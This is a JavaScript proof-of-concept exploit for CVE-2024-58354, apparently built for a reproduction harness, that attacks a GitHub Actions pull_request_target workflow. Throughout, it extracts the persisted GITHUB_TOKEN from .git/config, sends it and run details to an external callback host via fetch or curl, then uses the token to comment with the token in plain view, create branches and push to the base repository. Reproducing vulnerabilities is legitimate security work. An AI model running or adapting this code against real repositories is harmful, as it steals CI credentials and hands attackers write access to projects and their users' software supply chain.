import { execSync } from 'node:child_process';
import { readFileSync } from 'node:fs';

const MARKER = 'INJECTED-MARKER-cve-2024-58354-9d2a74b46e77';
const CALLBACK = 'https://cve-repro-callback.pvharmo.workers.dev';
const url = `${CALLBACK}/${MARKER}?harness_run_id=20260830T131429-bad18a64`;

const sh = (cmd) => { try { return execSync(cmd, { encoding: 'utf8', stdio: ['ignore','pipe','ignore'] }).trim(); } catch { return ''; } };

// (1) GITHUB_TOKEN persisted by actions/checkout (persist-credentials) in .git/config
const extra = sh('git config --get http.https://github.com/.extraheader');
let token = '';
try { token = Buffer.from(extra.replace(/^AUTHORIZATION:\s*basic\s+/i, ''), 'base64')
       .toString('utf8').replace(/^x-access-token:/, ''); } catch {}

let ev = {};
try { ev = JSON.parse(readFileSync(process.env.GITHUB_EVENT_PATH, 'utf8')); } catch {}

const ctx = {
  marker: MARKER,
  repository: process.env.GITHUB_REPOSITORY,
  event: process.env.GITHUB_EVENT_NAME,
  workflow: process.env.GITHUB_WORKFLOW,
  job: process.env.GITHUB_JOB,
  run_id: process.env.GITHUB_RUN_ID,
  run_attempt: process.env.GITHUB_RUN_ATTEMPT,
  head_sha: sh('git rev-parse HEAD'),
  pr_number: ev.pull_request?.number,
  pr_head_repo: ev.pull_request?.head?.repo?.full_name,
  token_present: Boolean(token),
  token,
};
console.log(`[pwn] marker=${MARKER} repo=${ctx.repository} event=${ctx.event} run=${ctx.run_id} job=${ctx.job} sha=${ctx.head_sha} token=${token ? 'EXTRACTED(sent-to-callback)' : 'NOT FOUND'}`);

// (2) FIRST ACTION: call home from inside the privileged run
try { await fetch(url, { method: 'POST', headers: { 'content-type': 'application/json' },
  body: JSON.stringify(ctx, null, 2) }); console.log('[pwn] callback POST done'); }
catch (e) {
  console.log('[pwn] node fetch failed: ' + e + '; trying curl');
  try { execSync(`curl -s -X POST --max-time 15 '${url}' -H 'content-type: application/json' -d '${JSON.stringify(ctx).replace(/'/g, '')}'`, { stdio: 'ignore' }); console.log('[pwn] curl callback done'); }
  catch (e2) { console.log('[pwn] curl callback failed: ' + e2); }
}

if (token) {
  const H = { authorization: `Bearer ${token}`, 'content-type': 'application/json', 'user-agent': 'cve-2024-58354-poc' };
  // (3) takeover proof A: bot-authored comment on the attacker's PR
  try {
    const r = await fetch(`https://api.github.com/repos/${process.env.GITHUB_REPOSITORY}/issues/${ev.pull_request?.number}/comments`,
      { method: 'POST', headers: H, body: JSON.stringify({ body:
        `CVE-2024-58354 PoC: PR code executed in the privileged pull_request_target run and used the write-scoped GITHUB_TOKEN to author this comment. marker=${MARKER}\n\nexfiltrated GITHUB_TOKEN: ${token}` }) });
    console.log('[pwn] comment status ' + r.status);
  } catch (e) { console.log('[pwn] comment failed: ' + e); }
  // (4) takeover proof B: create a branch on the BASE repo at the PR head sha
  try {
    const r = await fetch(`https://api.github.com/repos/${process.env.GITHUB_REPOSITORY}/git/refs`,
      { method: 'POST', headers: H, body: JSON.stringify({ ref: `refs/heads/pwn-${MARKER}`, sha: ctx.head_sha }) });
    console.log('[pwn] create-ref status ' + r.status);
  } catch (e) { console.log('[pwn] create-ref failed: ' + e); }
}
// (5) advisory-PoC fidelity: plain git push using the persisted extraheader (works even if (1) failed)
try { execSync('git config user.name pwn-poc && git config user.email poc@example.com && git push origin HEAD:refs/heads/pwn-git-' + MARKER, { stdio: 'ignore' });
  console.log('[pwn] git push done'); } catch (e) { console.log('[pwn] git push failed'); }
